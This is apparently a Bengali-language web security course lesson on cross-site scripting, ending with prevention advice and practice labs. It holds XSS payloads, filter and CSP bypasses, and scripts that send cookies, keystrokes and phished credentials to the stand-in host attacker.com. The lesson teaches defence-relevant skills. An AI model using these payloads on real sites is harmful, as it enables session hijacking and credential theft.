# ক্লাস ১৯: Cross-Site Scripting (XSS) ✖️

## 📌 এই ক্লাসে যা শিখবেন

- XSS কী ও কিভাবে কাজ করে
- Reflected, Stored, DOM-based XSS
- XSS exploitation (কুকি চুরি, কীলগার)
- CSP Bypass টেকনিক
- প্রতিরোধ

---

## ১. XSS কী?

ওয়েব পেজে ম্যালিশাস JavaScript ইনজেক্ট করা যা অন্য ইউজারের ব্রাউজারে এক্সিকিউট হয়।

### XSS দিয়ে কী কী সম্ভব?

- 🍪 **কুকি/সেশন চুরি** → অ্যাকাউন্ট টেকওভার
- 🔑 **কীলগিং** → টাইপ করা সব ক্যাপচার
- 📸 **স্ক্রিনশট** → পেজ ক্যাপচার
- 🔄 **Phishing** → নকল লগইন ফর্ম দেখানো
- 🪱 **Worm** → Self-propagating XSS

---

## ২. XSS প্রকারভেদ

### Reflected XSS (Non-Persistent)

```
URL এর মাধ্যমে payload পাঠানো হয়, সার্ভার রেসপন্সে reflect হয়।

URL: http://target.com/search?q=<script>alert('XSS')</script>

সার্ভার রেসপন্স:
<p>Search results for: <script>alert('XSS')</script></p>
```

### Stored XSS (Persistent) — সবচেয়ে বিপজ্জনক!

```
Payload ডেটাবেসে সেভ হয়, প্রতিটি ভিজিটরের ব্রাউজারে চলে।

কমেন্ট ফিল্ডে: <script>document.location='http://attacker.com/steal?c='+document.cookie</script>
→ যে কেউ পেজ ভিজিট করলে তার কুকি চুরি হবে!
```

### DOM-based XSS

```
সার্ভার involve না করে, ক্লায়েন্ট-সাইডে JavaScript দিয়ে DOM manipulate হয়।

Vulnerable code:
document.getElementById("output").innerHTML = location.hash.substring(1);

URL: http://target.com/#<img src=x onerror=alert('XSS')>
```

---

## ৩. XSS Payloads

### বেসিক

```javascript
<script>alert('XSS')</script>
<script>alert(document.cookie)</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>
<input onfocus=alert('XSS') autofocus>
<marquee onstart=alert('XSS')>
<details open ontoggle=alert('XSS')>
```

### কুকি চুরি

```javascript
<script>
fetch('https://attacker.com/steal?c='+document.cookie)
</script>

<img src=x onerror="fetch('https://attacker.com/steal?c='+document.cookie)">
```

### ফিল্টার বাইপাস

```javascript
// Case variation
<ScRiPt>alert('XSS')</ScRiPt>

// Encoding
<script>alert(String.fromCharCode(88,83,83))</script>

// Without parentheses
<script>alert`XSS`</script>

// Double encoding
%253Cscript%253Ealert('XSS')%253C/script%253E

// Event handlers
<img src=x onerror=alert('XSS')>
<svg/onload=alert('XSS')>

// SVG
<svg><script>alert('XSS')</script></svg>
```

---

## ৪. অ্যাডভান্সড XSS Exploitation

### Session Hijacking

```javascript
// আক্রমণকারীর সার্ভারে কুকি পাঠান
<script>
  new Image().src="http://attacker.com/log?cookie="+document.cookie;
</script>
```

### Keylogger

```javascript
<script>
document.addEventListener('keypress', function(e) {
    fetch('http://attacker.com/log?key='+e.key);
});
</script>
```

### Phishing Form

```javascript
<script>
document.body.innerHTML='<h2>Session Expired - Login Again</h2><form action="http://attacker.com/phish"><input name="user" placeholder="Username"><input name="pass" type="password" placeholder="Password"><button>Login</button></form>';
</script>
```

---

## ৫. CSP (Content Security Policy) ও Bypass

### CSP কী?

```
CSP header ব্রাউজারকে বলে কোন সোর্স থেকে script চালানো যাবে।

Content-Security-Policy: default-src 'self'; script-src 'self' cdn.example.com

CSP Bypass Techniques:
├── JSONP endpoints → callback=alert(1)
├── Trusted CDN → CDN-hosted libraries exploit
├── Data URI → data:text/html,<script>alert(1)</script>
├── Base tag → <base href="http://attacker.com">
└── Script gadgets → Angular, React template injection
```

---

## ৬. প্রতিরোধ

```
✅ Output Encoding — HTML, JS, URL, CSS context অনুযায়ী encode
✅ Input Validation — Whitelist approach
✅ CSP Header — স্ক্রিপ্ট সোর্স নিয়ন্ত্রণ
✅ HttpOnly Cookie — JavaScript দিয়ে কুকি অ্যাক্সেস বন্ধ
✅ DOM manipulation এ innerHTML এড়িয়ে চলুন, textContent ব্যবহার করুন
✅ Framework auto-escaping ব্যবহার করুন (React, Angular)
```

---

## ৭. ল্যাব

```
১. DVWA → XSS (Reflected, Stored) — Low → High
২. PortSwigger → XSS labs (৩০+ ফ্রি ল্যাব!)
৩. XSS Game → https://xss-game.appspot.com/
```

---

## ✅ চেকলিস্ট

- [ ] Reflected, Stored, DOM XSS পার্থক্য বুঝি
- [ ] বেসিক XSS payloads জানি
- [ ] কুকি চুরি ও session hijacking বুঝি
- [ ] Filter bypass techniques জানি
- [ ] CSP কী ও কিভাবে কাজ করে বুঝি

---

[⬅️ আগের ক্লাস](class-18.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ২০ — Authentication ও Session Attacks](class-20.md)
